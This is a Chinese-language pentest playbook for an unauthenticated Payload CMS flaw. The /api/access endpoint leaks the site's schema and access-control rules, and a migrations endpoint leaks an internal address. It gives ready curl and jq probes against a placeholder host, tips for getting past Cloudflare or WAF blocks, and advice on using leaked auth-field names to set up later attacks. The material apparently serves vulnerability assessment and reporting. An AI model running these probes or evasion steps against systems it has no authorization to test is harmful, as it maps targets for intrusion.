# Payload CMS 未授权 /api/access 泄露 schema 与访问控制矩阵

## 适用面 / 原理

Payload CMS（Node/Next.js 无头 CMS，后台在 `/admin`，REST 在 `/api`）内置 `/api/access` 端点，
原本供管理前端/自定义前端判断「当前用户能读写哪些集合与字段」。它返回一个固定结构的 JSON：

```json
{
  "collections": {
    "<slug>": {
      "fields": { "<fieldName>": { "...": "..." }, "...": {} },
      "read":    { "permission": true, "where": { "_status": { "equals": "published" } } },
      "create":  { "permission": false },
      "update":  { "permission": false },
      "delete":  { "permission": false }
    }
  },
  "globals": {
    "<slug>": { "fields": { "...": {} }, "read": { "permission": true } }
  }
}
```

若匿名请求也能拿到 200（未显式限制该端点 / 匿名被当作最低权限角色处理），就等于把整站
「集合名 + 字段名 + 哪集合公开读 + 读时的 where 过滤」一次性交出去。本身不含文档内容，属 low；
价值在于它是**精确的 API/字段地图**，可直接驱动后续未授权读取、参数爆破与注入面枚举。

同时 `/api/payload-migrations` 在插件未启用/未安装时返回 501，错误消息里会拼出内部应用
基址（如 `https://0.0.0.0:3100`），可推断内部端口与部署形态（容器内监听 3100 常见）。

## 前置条件

- 目标 HTTPS 可达；**不需要**账号 / Cookie / Authorization / CSRF token。
- 确认是 Payload：`/admin` 为 Payload 后台，`/api/<collection>` 返回
  `{"docs":[...],"totalDocs":N,...}` 信封。
- 若部署挂在 basePath（`/cms/api/...`），所有路径前要加该前缀。

## 步骤

### 1) 主探针：未授权取 access 矩阵

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -D access.hdr \
  'https://<HOST>/api/access' -H "User-Agent: $UA" -o access.json
wc -c access.json; head -c 300 access.json; echo
```

**判据**：`HTTP 200` + `content-type: application/json` + 顶层同时出现 `collections` 与 `globals`。
实测样本规模：9730 bytes、13 个 collection、3 个 global。

### 2) 解析：哪些集合匿名可读

```bash
jq -r '.collections | to_entries[] | select(.value.read.permission==true) | .key' access.json
```

命中的 slug 直接拼 `/api/<slug>?limit=1&depth=0` 做二次确认（200 + totalDocs 即为真读通）。

### 3) 解析：全字段清单

```bash
# collection 字段
jq -r '.collections | to_entries[] | .key as $c | .value.fields | keys[] | "/api/\($c)  .\(.)"' access.json
# global 字段
jq -r '.globals | to_entries[] | .key as $g | .value.fields | keys[] | "/api/globals/\($g)  .\(.)"' access.json
```

### 4) 解析：带 where 约束的公开读（过滤条件泄漏）

```bash
jq -r '.collections | to_entries[] | select(.value.read.where != null)
       | "\(.key) -> \(.value.read.where|tostring)"' access.json
```

典型输出 `news -> {"_status":{"equals":"published"}}`：说明草稿未公开，但过滤参数名已知，
可尝试 `?where[_status][equals]=draft` 等服务端过滤是否被 access 层真正抹掉（Payload 的
where 会与用户 where 做 AND，通常绕不过，但能确认过滤口径）。

### 5) 内部地址泄露

```bash
curl -sk -D- 'https://<HOST>/api/payload-migrations' -H "User-Agent: $UA"
# 501 {"message":"Cannot GET https://0.0.0.0:3100/api/payload-migrations"}
```

判据：501 且 message 中出现内部 `https://0.0.0.0:<port>/`。该 501 与「插件不存在」同义，
但错误消息由框架拼内部基址，仍属信息泄露（低价值，用于推断容器内端口）。

### 6) 阴性对照（必做）

```bash
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/api/users' -H "User-Agent: $UA"
```

- `/api/users` 401/403 且 `/api/access` 200 → 定性为 **access 端点单独暴露**（本条结论）。
- 两者都 200 → 全站鉴权缺失/反代匿名放行，结论升级但性质不同。
- `/api/access` 也 403/404 → 不成立，别硬报。

## 影响与报告口径

- 严重度 low：只泄 schema，不含业务数据与凭据。
- 但应与「集合读未授权」联动写：先由 `/api/access` 证明**哪些集合设计为公开读**，
  再用 `/api/<slug>` 证明实际读到多少文档，两者构成「配置缺陷 + 暴露面证据」的完整链。
- 若 access 矩阵里出现 `sessions`、`apiKeys`、`passwordResetToken` 等字段名，
  说明认证集合的字段结构也公开，可作为「后续 token 伪造/字段注入」的铺垫情报。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 404 | Payload 版本较早无此端点；或部署在 basePath 下（补 `/cms` 之类前缀） |
| 403 / 401 | 该端点被显式收紧，或反代/中间件要求登录；换 `--resolve` 直连源站再试 |
| 403 HTML / 1010 / 挑战页 | Cloudflare/WAF 拦无 UA 请求；补真实浏览器 UA、Origin/Referer |
| 200 但只返回 `{"collections":{},"globals":{}}` | 匿名角色被配置为空权限，端点仍暴露但无情报；记录为负面结论 |
| /api/payload-migrations 200 | 插件存在且暴露了迁移数据，升级处置 |
